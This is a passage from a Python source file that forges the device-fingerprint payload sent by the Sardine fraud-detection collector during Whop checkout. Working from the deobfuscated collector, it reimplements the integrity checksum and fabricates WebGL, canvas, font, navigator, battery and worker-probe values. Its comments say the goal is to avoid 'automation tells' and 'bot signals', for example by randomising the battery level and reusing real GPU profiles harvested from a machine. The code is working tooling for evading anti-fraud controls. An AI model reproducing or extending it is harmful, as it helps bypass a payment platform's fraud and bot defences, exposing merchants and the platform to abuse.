# the collector uses (o_/oN/oD/oR) are the vendored fflate gzip core; we
# reproduce the same on-wire bytes with stdlib gzip + hashlib.
#
# The plaintext is JSON.stringify({
#   deviceToken: <JWE cookie or ''>,
#   client: [[k,v]...] envelope,
#   payload: [[tag, value]...] device-intelligence array
# }) — client/payload are flat arrays of [string, string] tuples.
#
# No request headers are set on the POST (no Content-Type, no Authorization,
# no x-sardine-*); clientId/sessionKey travel inside the encrypted JSON
# `client` array. The response is JSON {deviceId, deviceToken, time} and
# the new deviceToken is persisted to the _immortal|deviceToken cookie.

SARDINE_EVENTS_URL = f'https://{SARDINE_COLLECTOR_DOMAIN}/v1/events'
# /v1/session-keys is only called by the collector when autoGenerateSessionKey
# is true — Whop always supplies its own sessionKey (whop-core.ssk), so this
# endpoint is never hit on the Whop checkout path. Kept for completeness.
SARDINE_SESSION_KEYS_URL = f'https://{SARDINE_COLLECTOR_DOMAIN}/v1/session-keys'
# The collector reports its own build as `sdkVersion`; live captures show the
# same value as `revision` (e.g. "2026-11-09-ddb4d81"), not a semver.
SARDINE_SDK_VERSION = SARDINE_REVISION

# Math fingerprint (fpjs Math.* probe at fixed arguments) — engine-stable,
# not device-stable. Verbatim from the live Chrome 147 / V8 capture
# (2026-11-09-ddb4d81). Used by the synthetic fallback builder; the template
# path carries the harvested string instead.
_SARDINE_MATHFP = (
    '{"acos":1.4473588658278522,"acosh":709.889355822726,'
    '"acoshPf":355.291251501643,"asin":0.12343746096704435,'
    '"asinh":0.881373587019543,"asinhPf":0.8813735870195429,'
    '"atanh":0.5493061443340548,"atanhPf":0.5493061443340548,'
    '"atan":0.4636476090008061,"sin":0.8178819121159085,'
    '"sinh":1.1752011936438014,"sinhPf":2.534342107873324,'
    '"cos":-0.8390715290095377,"cosh":1.5430806348152437,'
    '"coshPf":1,"tan":-1.4214488238747245,'
    '"tanh":0.7615941559557649,"tanhPf":0.7615941559557649,'
    '"exp":2.718281828459045,"expm1":1.718281828459045,'
    '"expm1Pf":1.718281828459045,"log1p":2.3978952727983707,'
    '"log1pPf":2.3978952727983707,"powPI":1.9275814160560206e-50,'
    '"cosV2":-0.40677759702517235}')


def _sardine_sdDt_checksum(client_pairs, payload_pairs):
    """Reproduce the collector's `sdDt` integrity tag (function cj in the
    deobfuscated collector): first 16 hex chars of SHA-512 over
    "<userAgent>,<time>,<timezone>,<payloadLen>", with hex letters a-f
    remapped to digits 0-5. It is a tamper-check in the plaintext, not a
    cryptographic key."""
    def _lookup(pairs, key):
        for k, v in pairs:
            if k == key:
                return v
        return ''

    ua = _lookup(payload_pairs, 'userAgent')
    tz = _lookup(payload_pairs, 'timezone')
    t = _lookup(client_pairs, 'time')
    n = len(payload_pairs)
    digest_input = f'{ua},{t},{tz},{n}'
    h = hashlib.sha512(digest_input.encode()).hexdigest()
    out = []
    for ch in h[:16]:
        if ch.isdigit():
            out.append(ch)
        else:
            # a-f -> 0-5
            out.append(str(ord(ch) - 97))
    return ''.join(out)


def _sardine_p209_webgl(identity):
    """p209 — the real collector's WebGL parameter dump (JSON object):
    version/vendor/vendorUnmasked/renderer/rendererUnmasked/shadingLanguageVersion
    from gl.getParameter(). When a real-GPU profile was harvested, every
    value is the actual gl.getParameter() output of a Chrome on this machine
    (sardine_device.py harvester); otherwise the static identity values."""
    wv = identity['webgl_vendor']
    wr = identity['webgl_renderer']
    prof = identity.get('device_profile') or {}
    webgl = prof.get('webgl') or {}
    return json.dumps({
        'version': webgl.get('version') or 'WebGL 1.0 (OpenGL ES 2.0 Chromium)',
        'vendor': webgl.get('vendor') or ('WebKit' if not identity['is_mobile'] else wv.split(' (')[0]),
        'vendorUnmasked': wv,
        'renderer': webgl.get('renderer') or 'WebKit WebGL',
        'rendererUnmasked': wr,
        'shadingLanguageVersion': (webgl.get('shadingLanguageVersion')
                                   or 'WebGL GLSL ES 1.0 (OpenGL ES GLSL ES 1.0 Chromium)'),
    })


def _j(obj, **kwargs):
    """json.dumps with the collector's compact separators (no
    spaces after , / :) — the real collector serializes every
    payload value without whitespace."""
    return json.dumps(obj, separators=(",", ":"), **kwargs)


def _sardine_navigator_obj(identity, language):
    """p212 'navigator' — the collector serializes navigator + userAgentData
    high-entropy values + window.navigator own keys as JSON. Chrome-on-Windows
    userAgentData brands must agree with the UA brand list."""
    brands = [
        {'brand': 'Not-A.Brand', 'version': '99'},
        {'brand': 'Google Chrome', 'version': CHROME_MAJOR},
        {'brand': 'Chromium', 'version': CHROME_MAJOR},
    ]
    languages = [language, language.split('-')[0]]
    if identity['is_mobile']:
        uad = {
            'brands': brands,
            'mobile': True,
            'platform': 'Android',
            'platformVersion': '10.0.0',
            'architecture': 'arm',
            'bitness': '64',
            'model': 'Pixel 7',
            'uaFullVersion': CHROME_FULL,
        }
    else:
        uad = {
            'brands': brands,
            'mobile': False,
            'platform': 'Windows',
            'platformVersion': '19.0.0',
            'architecture': 'x86',
            'bitness': '64',
            'model': '',
            'uaFullVersion': CHROME_FULL,
        }
    nav = {
        'language': language,
        'languages': languages,
        'userAgent': identity['user_agent'],
        'platform': identity['platform'],
        'hardwareConcurrency': identity['hardware_concurrency'],
        'deviceMemory': identity['device_memory_gb'],
        'maxTouchPoints': identity['max_touch_points'],
        'vendor': 'Google Inc.',
        'webdriver': False,
        'pdfViewerEnabled': True,
        'doNotTrack': None,
        'cookieEnabled': True,
        'onLine': True,
        'product': 'Gecko',
        'productSub': '20030107',
        'vendorSub': '',
        'appCodeName': 'Mozilla',
        'appName': 'Netscape',
        'appVersion': identity['user_agent'].replace('Mozilla/', ''),
        'buildID': '20181001000000',
        'userAgentData': uad,
    }
    return _j(nav)


def _sardine_window_details(identity):
    """windowDetails — the collector JSONs {innerHeight, innerWidth,
    outerWidth, outerHeight, devicePixelRatio, statusbar_visible, length,
    modified, external, hasFocus}. 'modified' = own property names of screen;
    'external' = window.external.toString() (Chrome returns a function)."""
    wv = identity['webgl_vendor']
    return _j({
        'innerHeight': identity['inner_height'],
        'innerWidth': identity['inner_width'],
        'outerWidth': identity['screen_width'],
        'outerHeight': identity['screen_height'],
        'devicePixelRatio': identity['device_pixel_ratio'],
        'length': 0,
        'modified': ['availHeight', 'availWidth', 'colorDepth', 'height',
                     'isExtended', 'onchange', 'orientation', 'pixelDepth',
                     'width'],
        'external': 'function toString() { [native code] }',
        'hasFocus': True,
    })


def _sardine_document_details(is_mobile):
    """documentDetails — sorted own property names of document. The list is
    stable per Chrome build; a Python sort of the real Chrome 138 set."""
    base = [
        ' adoptedStyleSheets', 'URL', 'activeElement', 'adoptedStyleSheets',
        'alinkColor', 'all', 'anchors', 'applets', 'baseURI', 'bgColor',
        'body', 'characterSet', 'charset', 'childElementCount', 'childNodes',
        'children', 'compatMode', 'contentType', 'cookie', 'currentScript',
        'defaultView', 'designMode', 'dir', 'doctype', 'documentElement',
        'documentURI', 'domain', 'embeds', 'featurePolicy', 'fgColor',
        'firstElementChild', 'fonts', 'forms', 'fragmentDirective',
        'fullscreen', 'fullscreenElement', 'fullscreenEnabled', 'head',
        'hidden', 'images', 'implementation', 'inputEncoding', 'isConnected',
        'lastElementChild', 'lastModified', 'linkColor', 'links', 'location',
        'pictureInPictureElement', 'pictureInPictureEnabled', 'plugins',
        'pointerLockElement', 'preferredStylesheetSet', 'readyState',
        'referrer', 'rootElement', 'scripts', 'scrollingElement',
        'selectedStylesheetSet', 'styleSheets', 'stylesheets', 'timeline',
        'title', 'visibilityState', 'vlinkColor', 'xmlEncoding', 'xmlStandalone',
        'xmlVersion',
    ]
    return _j(sorted(x.strip() for x in base))


def _sardine_screen_details(identity):
    """screenDetails — recursive dump of window.screen minus functions, plus
    'modified' = own property names of screen. Values must agree with the
    identity's screen numbers. Live capture (2026-11-09-ddb4d81) shape:
    orientation.onchange and top-level onchange serialize as {} and
    isExtended:false / modified:[] ride at the end."""
    return _j({
        'availWidth': identity['screen_avail_width'],
        'availHeight': identity['screen_avail_height'],
        'width': identity['screen_width'],
        'height': identity['screen_height'],
        'colorDepth': identity['color_depth'],
        'pixelDepth': identity['color_depth'],
        'availLeft': 0,
        'availTop': 0,
        'orientation': {
            'angle': 0,
            'type': 'landscape-primary' if identity['screen_width'] >= identity['screen_height'] else 'portrait-primary',
            'onchange': {},
        },
        'onchange': {},
        'isExtended': False,
        'modified': [],
    })


def _sardine_browser_details(identity, language):
    """browserDetails (o9 in the collector) — engine/kind/version tuple JSON
    that the collector derives from the UA. Chrome desktop vs Android differ
    only in kind/version."""
    if identity['is_mobile']:
        return _j({'kind': 'Chrome', 'engine': 'blink',
                           'version': CHROME_MAJOR, 'mobile': True})
    return _j({'kind': 'Chrome', 'engine': 'blink',
                       'version': CHROME_MAJOR, 'mobile': False})


def _sardine_media_devices(identity):
    """mediaDevices (u5) — enumerateDevices() filtered to a/v kinds. A real
    Chrome/Windows laptop exposes the default devices; labels are empty
    without permission (that's normal for a fresh visitor)."""
    if identity['is_mobile']:
        return _j([
            {'deviceId': 'default', 'kind': 'audioinput', 'label': '',
             'groupId': _sardine_fake_group(1)},
            {'deviceId': 'default', 'kind': 'videoinput', 'label': '',
             'groupId': _sardine_fake_group(2)},
            {'deviceId': 'default', 'kind': 'audiooutput', 'label': '',
             'groupId': _sardine_fake_group(1)},
        ])
    return _j([
        {'deviceId': 'default', 'kind': 'audioinput', 'label': '',
         'groupId': _sardine_fake_group(1)},
        {'deviceId': 'default', 'kind': 'videoinput', 'label': '',
         'groupId': _sardine_fake_group(2)},
        {'deviceId': 'default', 'kind': 'audiooutput', 'label': '',
         'groupId': _sardine_fake_group(1)},
    ])


def _sardine_fake_group(n):
    import secrets as _s
    return _s.token_hex(16)


def _sardine_notification_permissions():
    """notificationPermissions (u2) — Notification.permission +
    permissions.query({name:'notifications'}).state. Default is
    default/default on a fresh profile."""
    return _j([
        {'type': 'NotificationPermission', 'state': 'default'},
        {'type': 'permissionState', 'state': 'prompt'},
    ])


def _sardine_mime_types_ok():
    """mimeTypes — 'true' when navigator.mimeTypes prototype chain matches
    MimeTypeArray/MimeType (it does in real Chrome)."""
    return 'true'


def _sardine_p200_createelement():
    """p200 (sr) — Object.getOwnPropertyDescriptor(document,'createElement').
    Live capture (2026-11-09-ddb4d81, hidden iframe): the descriptor read
    throws inside the sandboxed frame -> UnexpectedBehaviour {'r':-1,'o':null}."""
    return _j({'r': -1, 'o': None})


def _sardine_p201_mediacaps():
    """p201 (sn) — mediaCapabilities.decodingInfo for an mp3 probe."""
    return _j({'r': 0, 'o': {'supported': True, 'smooth': True,
                                     'powerEfficient': True}})


def _sardine_p202_websocket():
    """p202 (si) — WebSocket supported check: {'r':0,'o':true}."""
    return _j({'r': 0, 'o': True})


def _sardine_p203_ports():
    """p203 (u8) — port scan via RTCPeerConnection ICE stats against
    localhost:7070/7071 (Sardine dev-helper ports; closed on real machines
    too, so Success with an empty stats list)."""
    return _j({'r': 0, 'o': []})


def _sardine_p204_ua_delete(identity):
    """p204 (u7) — delete navigator.userAgent then read it back. Live capture:
    the delete succeeds on the iframe's own navigator instance and the read
    returns the UA string unchanged -> {'r':0,'o':<userAgent>}."""
    return _j({'r': 0, 'o': identity['user_agent']})


def _sardine_p205_worker(identity, language):
    """p205 (cp) — the OffscreenCanvas worker probe. The collector posts the
    worker's UA/languages/hardwareConcurrency/platform/webGLVendor/
    webGLRenderer plus isMainContextSame (worker values must equal main
    thread values — a spoofed page UA diverging from the worker UA is a
    classic automation tell). We emit full agreement."""
    wv = identity['webgl_vendor']
    wr = identity['webgl_renderer']
    return _j({
        'r': 0,
        'o': {
            'webGLVendor': wv,
            'webGLRenderer': wr,
            'userAgent': identity['user_agent'],
            'languages': [language, language.split('-')[0]],
            'platform': identity['platform'],
            'hardwareConcurrency': identity['hardware_concurrency'],
            'isMainContextSame': True,
        },
    })


def _sardine_p206_font_probe(font_list):
    """p206 (u9) — offsetWidth font-detection probe. Live capture shape:
    {'r':0,'o':'[<5 detected font names as a JSON string>]','t':<ms>}. The
    names must be a subset of the font list the payload itself reports —
    a p206 naming fonts absent from the `font` entries contradicts itself."""
    pool = font_list or (
        'Calibri', 'Franklin Gothic', 'MS UI Gothic', 'Marlett',
        'Segoe UI Light', 'Segoe UI', 'Tahoma', 'Verdana')
    sample = sorted(random.sample(list(pool), min(5, len(pool))))
    return _j({'r': 0, 'o': _j(sample), 't': 5})


def _sardine_p208_url_protocol2():
    """p208 — document.location.protocol probe in the hidden iframe about
    srcdoc context. Live capture: {'r':0,'o':'file:'}."""
    return _j({'r': 0, 'o': 'file:'})


def _sardine_p212_idbdur():
    """p212 — indexedDB open/transaction duration signal list. Live shape:
    {'r':0,'o':'[{"signal":"idbdur","fired":true,"detail":"<seconds>"}]','t':<ms>}.
    detail is the elapsed seconds string of the idb open (sub-second here)."""
    return _j({
        'r': 0,
        'o': _j([{'signal': 'idbdur', 'fired': True,
                          'detail': f'{random.uniform(0.4, 1.8):.16f}'}]),
        't': random.randint(150, 600),
    })


def _sardine_p213_color_depth():
    """p213 — screen.colorDepth sanity probe. Live capture: {'r':0,'o':255}."""
    return _j({'r': 0, 'o': 255, 't': 0})


def _sardine_p214_accent_color():
    """p214 — Windows accent-color CSS probe. Live capture (default Windows
    accent): {'r':0,'o':'rgb(0, 120, 212)','t':1}."""
    return _j({'r': 0, 'o': 'rgb(0, 120, 212)', 't': 1})


def _sardine_p223_system_fonts():
    """p223 — the collector's own system-font-settings dump (caption/icon/
    menu/message-box/small-caption/status-bar). Live capture on a stock
    Windows box — stable per OS install, not per identity."""
    return _j({
        'r': 0,
        'o': _j({
            'caption': 'Arial', 'icon': 'Arial', 'menu': '"Segoe UI"',
            'message-box': 'Arial', 'small-caption': '"Segoe UI"',
            'status-bar': '"Segoe UI"',
        }),
        't': 0,
    })


def _sardine_p210_webgl_params(identity):
    """p210 (ca) — WebGL contextAttributes + parameters + shader precisions
    + extension parameters, each sha256-hashed by the collector. When a real
    GPU profile was harvested, the parameters/extensions/precisions are the
    ACTUAL values this machine's Chrome reports — hash-consistent with a GPU
    Sardine's model DB knows. Static fallback only when no harvester."""
    wv = identity['webgl_vendor']
    wr = identity['webgl_renderer']
    prof = identity.get('device_profile') or {}
    webgl = prof.get('webgl') or {}

    ctx_attrs = webgl.get('contextAttributes') or {
        'alpha': True, 'antialias': True, 'depth': True,
        'desynchronized': False, 'failIfMajorPerformanceCaveat': False,
        'powerPreference': 'default', 'premultipliedAlpha': True,
        'preserveDrawingBuffer': False, 'stencil': False, 'xrCompatible': False}
    params = webgl.get('parameters') or {
        'ALPHA_BITS': 8, 'BLUE_BITS': 8, 'GREEN_BITS': 8, 'RED_BITS': 8,
        'DEPTH_BITS': 24, 'STENCIL_BITS': 0, 'MAX_TEXTURE_SIZE': 16384,
        'MAX_RENDERBUFFER_SIZE': 16384, 'MAX_VERTEX_ATTRIBS': 16,
        'MAX_VERTEX_UNIFORM_VECTORS': 4096, 'MAX_VARYING_VECTORS': 30,
        'MAX_FRAGMENT_UNIFORM_VECTORS': 1024, 'MAX_TEXTURE_IMAGE_UNITS': 16,
        'MAX_COMBINED_TEXTURE_IMAGE_UNITS': 32,
        'ALIASED_LINE_WIDTH_RANGE': [1, 1], 'ALIASED_POINT_SIZE_RANGE': [1, 1024],
        'MAX_VERTEX_TEXTURE_IMAGE_UNITS': 16,
        'UNMASKED_VENDOR_WEBGL': wv, 'UNMASKED_RENDERER_WEBGL': wr,
    }
    aniso = webgl.get('anisotropy')
    ext_params = {'MAX_TEXTURE_MAX_ANISOTROPY_EXT': aniso} if aniso else {}
    precisions = webgl.get('shaderPrecisions') or {
        'VERTEX_HIGH_FLOAT': [127, 127, 23], 'FRAGMENT_HIGH_FLOAT': [127, 127, 23]}
    extensions = webgl.get('extensions') or [
        'ANGLE_instanced_arrays', 'EXT_blend_minmax',
        'EXT_color_buffer_half_float', 'EXT_disjoint_timer_query',
        'EXT_float_blend', 'EXT_frag_depth', 'EXT_shader_texture_lod',
        'EXT_texture_compression_bptc', 'EXT_texture_compression_rgtc',
        'EXT_texture_filter_anisotropic', 'KHR_parallel_shader_compile',
        'OES_element_index_uint', 'OES_fbo_render_mipmap',
        'OES_standard_derivatives', 'OES_texture_float',
        'OES_texture_float_linear', 'OES_texture_half_float',
        'OES_texture_half_float_linear', 'OES_vertex_array_object',
        'WEBGL_color_buffer_float', 'WEBGL_compressed_texture_s3tc',
        'WEBGL_compressed_texture_s3tc_srgb',
        'WEBGL_debug_renderer_info', 'WEBGL_debug_shaders',
        'WEBGL_depth_texture', 'WEBGL_draw_buffers',
        'WEBGL_lose_context', 'WEBGL_multi_draw']

    def _h(obj):
        return hashlib.sha256(_j(obj, sort_keys=True).encode()).hexdigest()
    return {
        'ca': _h(ctx_attrs),
        'pm': _h(params),
        'sp': _h(precisions),
        'xe': _h(extensions),
        'xp': _h(ext_params),
        'xu': [],
    }


# GL enum -> fpjs parameter label used by the collector's `webgl` entries
# (live capture: 'webgl aliased line width range:[1, 1]', ...).
_WEBGL_PARAM_LABELS = (
    ('ALIASED_LINE_WIDTH_RANGE', 'aliased line width range'),
    ('ALIASED_POINT_SIZE_RANGE', 'aliased point size range'),
    ('ALPHA_BITS', 'alpha bits'),
    ('BLUE_BITS', 'blue bits'),
    ('DEPTH_BITS', 'depth bits'),
    ('GREEN_BITS', 'green bits'),
    ('MAX_COMBINED_TEXTURE_IMAGE_UNITS', 'max combined texture image units'),
    ('MAX_CUBE_MAP_TEXTURE_SIZE', 'max cube map texture size'),
    ('MAX_FRAGMENT_UNIFORM_VECTORS', 'max fragment uniform vectors'),
    ('MAX_RENDERBUFFER_SIZE', 'max render buffer size'),
    ('MAX_TEXTURE_IMAGE_UNITS', 'max texture image units'),
    ('MAX_TEXTURE_SIZE', 'max texture size'),
    ('MAX_VARYING_VECTORS', 'max varying vectors'),
    ('MAX_VERTEX_ATTRIBS', 'max vertex attribs'),
    ('MAX_VERTEX_TEXTURE_IMAGE_UNITS', 'max vertex texture image units'),
    ('MAX_VERTEX_UNIFORM_VECTORS', 'max vertex uniform vectors'),
    ('MAX_VIEWPORT_DIMS', 'max viewport dims'),
    ('RED_BITS', 'red bits'),
    ('STENCIL_BITS', 'stencil bits'),
    ('SUBPIXEL_BITS', 'subpixel bits'),
)


def _sardine_webgl_param_entries(identity):
    """The collector's `webgl` entries: one `extensions:<a;b;c>` line plus one
    `webgl <param label>:<value>` line per getParameter probe (fpjs naming).
    Harvested parameters are the real machine's; the static fallback pool is
    the standard Chrome/Windows set."""
    prof = identity.get('device_profile') or {}
    webgl = prof.get('webgl') or {}
    extensions = webgl.get('extensions') or [
        'ANGLE_instanced_arrays', 'EXT_blend_minmax', 'EXT_clip_control',
        'EXT_color_buffer_half_float', 'EXT_depth_clamp',
        'EXT_disjoint_timer_query', 'EXT_float_blend', 'EXT_frag_depth',
        'EXT_polygon_offset_clamp', 'EXT_shader_texture_lod',
        'EXT_texture_compression_bptc', 'EXT_texture_compression_rgtc',
        'EXT_texture_filter_anisotropic',
        'EXT_texture_mirror_clamp_to_edge', 'EXT_sRGB',
        'KHR_parallel_shader_compile', 'OES_element_index_uint',
        'OES_fbo_render_mipmap', 'OES_standard_derivatives',
        'OES_texture_float', 'OES_texture_float_linear',
        'OES_texture_half_float', 'OES_texture_half_float_linear',
        'OES_vertex_array_object', 'WEBGL_blend_func_extended',
        'WEBGL_color_buffer_float', 'WEBGL_compressed_texture_s3tc',
        'WEBGL_compressed_texture_s3tc_srgb', 'WEBGL_debug_renderer_info',
        'WEBGL_debug_shaders', 'WEBGL_depth_texture', 'WEBGL_draw_buffers',
        'WEBGL_lose_context', 'WEBGL_multi_draw', 'WEBGL_polygon_mode']
    entries = [f'extensions:{ ";".join(extensions) }'.replace(' ', '')]
    params = webgl.get('parameters') or {}
    for enum, label in _WEBGL_PARAM_LABELS:
        val = params.get(enum)
        if val is None:
            val = {
                'ALIASED_LINE_WIDTH_RANGE': [1, 1],
                'ALIASED_POINT_SIZE_RANGE': [1, 1024],
                'ALPHA_BITS': 8, 'BLUE_BITS': 8, 'GREEN_BITS': 8,
                'RED_BITS': 8, 'DEPTH_BITS': 24, 'STENCIL_BITS': 0,
                'MAX_TEXTURE_SIZE': 16384, 'MAX_RENDERBUFFER_SIZE': 16384,
                'MAX_CUBE_MAP_TEXTURE_SIZE': 16384,
                'MAX_VIEWPORT_DIMS': [32767, 32767],
                'MAX_VERTEX_ATTRIBS': 16,
                'MAX_VERTEX_UNIFORM_VECTORS': 4096,
                'MAX_FRAGMENT_UNIFORM_VECTORS': 1024,
                'MAX_VARYING_VECTORS': 30,
                'MAX_COMBINED_TEXTURE_IMAGE_UNITS': 32,
                'MAX_TEXTURE_IMAGE_UNITS': 16,
                'MAX_VERTEX_TEXTURE_IMAGE_UNITS': 16,
                'SUBPIXEL_BITS': 4,
            }.get(enum)
        if val is None:
            continue
        if isinstance(val, (list, tuple)):
            val = '[' + ', '.join(str(v) for v in val) + ']'
        entries.append(f'webgl {label}:{val}')
    # renderer/vendor/version + shader precisions close the block (live order)
    entries.append('webgl renderer:WebKit WebGL')
    entries.append('webgl shading language version:'
                   'WebGL GLSL ES 1.0 (OpenGL ES GLSL ES 1.0 Chromium)')
    entries.append('webgl vendor:WebKit')
    entries.append('webgl version:WebGL 1.0 (OpenGL ES 2.0 Chromium)')
    entries.append(f'webgl unmasked vendor:{identity["webgl_vendor"]}')
    entries.append(f'webgl unmasked renderer:{identity["webgl_renderer"]}')
    precisions = webgl.get('shaderPrecision') or {
        'VERTEX_HIGH_FLOAT': [23, 127, 127], 'VERTEX_MEDIUM_FLOAT': [23, 127, 127],
        'VERTEX_LOW_FLOAT': [23, 127, 127], 'FRAGMENT_HIGH_FLOAT': [23, 127, 127],
        'FRAGMENT_MEDIUM_FLOAT': [23, 127, 127], 'FRAGMENT_LOW_FLOAT': [23, 127, 127],
        'VERTEX_HIGH_INT': [0, 31, 30], 'VERTEX_MEDIUM_INT': [0, 31, 30],
        'VERTEX_LOW_INT': [0, 31, 30], 'FRAGMENT_HIGH_INT': [0, 31, 30],
        'FRAGMENT_MEDIUM_INT': [0, 31, 30], 'FRAGMENT_LOW_INT': [0, 31, 30],
    }
    for kind in ('vertex', 'fragment'):
        for dtype in ('float', 'int'):
            for grade in ('high', 'medium', 'low'):
                trio = precisions.get(
                    f'{kind.upper()}_{grade.upper()}_{dtype.upper()}')
                if not trio:
                    trio = [0, 31, 30] if dtype == 'int' else [23, 127, 127]
                entries.append(
                    f'webgl {kind} shader {grade} {dtype} precision:{trio[0]}')
                entries.append(
                    f'webgl {kind} shader {grade} {dtype} '
                    f'precision rangeMin:{trio[1]}')
                entries.append(
                    f'webgl {kind} shader {grade} {dtype} '
                    f'precision rangeMax:{trio[2]}')
    # payload entries are [tag, value] pairs — every line above is a `webgl`
    # tag in the live capture.
    return [['webgl', e] for e in entries]


def _sardine_p211_screen_details(identity):
    """p211 — getScreenDetails() wrapped in the collector's result envelope.
    Live capture: {'r':0,'o':<screen dump + modified:[...props + Screen
    methods...] + rfpActive:false>} — both extra keys sit INSIDE `o`."""
    scr = json.loads(_sardine_screen_details(identity))
    scr['modified'] = ['availWidth', 'availHeight', 'width', 'height',
                       'colorDepth', 'pixelDepth', 'availLeft', 'availTop',
                       'orientation', 'constructor', 'onchange', 'isExtended',
                       'addEventListener', 'dispatchEvent',
                       'removeEventListener', 'when']
    scr['rfpActive'] = False
    return _j({'r': 0, 'o': scr})


def _sardine_p212_process():
    """'process' (u3) — window.process is undefined in a browser: the
    collector JSONs {'message':'window.process is undefined'}."""
    return _j({'message': 'window.process is undefined'})


def _sardine_build_payload(identity, tz_name, tz_offset_min, language, now_ms):
    """Build the device-intelligence `payload` array as [tag, value] string
    tuples, mirroring the REAL collector payload schema (cG in the
    deobfuscated collector.min.4ac838c.js) — same keys, same casing, same
    order. The server scores payload completeness: missing keys the browser
    always sends (navigator, windowDetails, screenDetails, p200-p212, ...)
    look like a crippled collector, which is itself a bot signal.

    Real collector push order (decoded from cG):
      k001(dns, only when enableDNS — collector adds it server-side via the
           d.sardine.ai probe, we emit the marker), sdkVersion,
           <fingerprint2 components>, webrtcDetails, cL entries,
           canvasHash, prefersReducedMotion, battery, ColorGamut,
           ContrastPreference, isCookiesEnabled, isColorForced, isHDR,
           isColorInverted, MathFp, MonochromeDepth, OsCpu, VendorFlavors,
           Vendor, navigator, globalVariables, windowDetails,
           documentDetails, screenDetails, botDetails, browserDetails,
           notificationPermissions, process, mimeTypes, mediaDevices,
           p200, p201, p202, p203, p204, p205, p206, p208, p209, p210,
           p211, p212, timestamps, sdDt
    """
    ua = identity['user_agent']
    sw, sh = identity['screen_width'], identity['screen_height']
    aw, ah = identity['screen_avail_width'], identity['screen_avail_height']
    dpr = identity['device_pixel_ratio']
    cd = identity['color_depth']
    hc = identity['hardware_concurrency']
    dm = identity['device_memory_gb']
    wv = identity['webgl_vendor']
    wr = identity['webgl_renderer']
    languages = [language, language.split('-')[0]]

    # timezoneOffset is JS getTimezoneOffset() = minutes WEST of UTC.
    tz_off = -tz_offset_min

    # Battery API: live captures (2026-11-09-ddb4d81) show the hidden
    # collector iframe DOES expose getBattery on desktop Chromium, so both
    # identity classes emit the trio. A constant 100%/charging level across
    # runs is its own tell, so the level wobbles.
    battery_entries = [
        ['batteryLevel', f'{random.randint(25, 99) / 100:.2f}'],
        ['isCharging', 'false' if random.random() < 0.85 else 'true'],
        ['hasBatteryAPI', 'true'],
    ]

    payload = [
        # k001 — DNS-probe token. The collector generates a ~30-char random
        # token and requests https://<token>.d.sardine.ai/bg.png; the token
        # is pushed as k001 so the backend can correlate the DNS resolution
        # (a real browser resolves it; a bot that skips DNS shows no probe).
        # The SAME token is generated in generate_identity and resolved from
        # _fire_fraud_collectors.
        ['k001', identity.get('sardine_dns_token')
         or _sardine_dns_token(identity)],
        ['sdkVersion', SARDINE_SDK_VERSION],
        ['userAgent', ua],
        ['webdriver', 'false'],
        ['language', language],
        ['colorDepth', str(cd)],
        ['deviceMemory', str(dm)],
        ['hardwareConcurrency', str(hc)],
        ['screenResolution', f'{sw}x{sh}'],
        ['timezoneOffset', str(tz_off)],
        ['timezone', tz_name],
        ['sessionStorage', 'true'],
        ['localStorage', 'true'],
        ['indexedDb', 'true'],
        ['addBehavior', 'false'],
        ['openDatabase', 'false'],
        # Live collector reports 'not available', not 'undefined'.
        ['cpuClass', 'not available'],
        # platform must agree with the UA — a Win32 platform string on an
        # Android UA (or vice versa) is a collector-level contradiction.
        ['platform', 'Linux armv8l' if identity['is_mobile'] else 'Win32'],
        ['webglVendorAndRenderer', f'{wv}~{wr}'],
        ['hasLiedLanguages', 'false'],
        ['hasLiedResolution', 'false'],
        ['hasLiedOs', 'false'],
        ['hasLiedBrowser', 'false'],
        # Live collector joins the touch tuple with commas
        # ('0,false,false' desktop / '1,true,true' Android), not JSON.
        ['touchSupport',
         f"{identity['max_touch_points']},"
         f"{'true' if identity['max_touch_points'] else 'false'},"
         f"{'true' if identity['max_touch_points'] else 'false'}"],
    ]
    # fonts: use the REAL locally-detected font set when harvested (the
    # collector enumerates via offsetWidth probes — a font list that doesn't
    # match the machine's canvasHash is an inconsistency); else the static
    # Chrome/Windows set. The collector pushes one `font` entry per font.
    font_list = identity.get('fonts') or (
        'Arial', 'Arial Black', 'Arial Narrow', 'Calibri', 'Cambria',
        'Candara', 'Comic Sans MS', 'Consolas', 'Courier', 'Courier New',
        'Georgia', 'Impact', 'Segoe UI', 'Tahoma', 'Times New Roman',
        'Trebuchet MS', 'Verdana')
    if identity['is_mobile']:
        font_list = ('Arial', 'Courier New', 'Georgia', 'Roboto',
                     'Times New Roman')
    for fnt in font_list:
        payload.append(['font', fnt])

    # audio — OfflineAudioContext oscillator sum. Chrome/Windows values sit
    # at 124.0434…; the exact live capture value is the classic Chrome one.
    _audio = (identity.get('device_profile') or {}).get('audio')
    payload.append(['audio', f'{_audio}' if _audio else '124.04347527516074'])

    # webglImageHash — sha256 of the fpjs WebGL rendered probe. Real pixels
    # when harvested (this is the one hash Sardine can reproduce only with
    # a matching GPU; a wrong-but-present hash beats a missing one only if
    # consistent, so keep the static synthetic one otherwise).
    _gl_img = (identity.get('device_profile') or {}).get('webglImage') or ''
    payload.append(['webglImageHash',
                    hashlib.sha256(_gl_img.encode()).hexdigest()
                    if _gl_img else ''])

    payload += _sardine_webgl_param_entries(identity)

    # Live capture: the collector's STUN gather runs on a budget inside the
    # hidden iframe and reports the literal timeout string when it loses the
    # race (the common case). Keeping network_v1 srflx empty in browser_info
    # tells the same story — see build_device_fingerprint.
    payload.append(['webrtcDetails', 'webrtc collection timed out'])

    payload += [
        ['hasNavigatorGeolocation', 'true'],
        ['pluginsTypeCheck', 'true'],
        # The collector runs in a hidden iframe about:srcdoc context —
        # window.chrome is NOT exposed there (live: false), pluginsLength 0
        # and document.cookie is blocked (isCookiesEnabled false). The old
        # values (true / 5 plugins / cookies true) described a top-level
        # page and contradicted the iframe framing.
        ['hasWindowChrome', 'false'],
        ['hasWindowPhantom', 'false'],
        ['browserExtensions', '[]'],
        ['isBrave', 'false'],
        ['isCryptoLibraryAvailable', 'true'],
        ['pluginsLength', '0'],
        # canvas fingerprint — the collector renders the fpjs 2D probe on a
        # real canvas and sha256-hashes the result. When harvested, use the
        # ACTUAL pixel hash of this machine's canvas (GPU + font rendering
        # path baked in); else hash the synthetic data-URL string.
        ['canvasHash', (
            hashlib.sha256(
                (identity.get('device_profile') or {}).get('canvasDataURL', '').encode()
            ).hexdigest()
            if (identity.get('device_profile') or {}).get('canvasDataURL')
            else hashlib.sha256(
                _sardine_canvas_fp(identity).encode()).hexdigest())],
        ['prefersReducedMotion', 'false'],
    ] + battery_entries + [
        ['ColorGamut', 'srgb'],
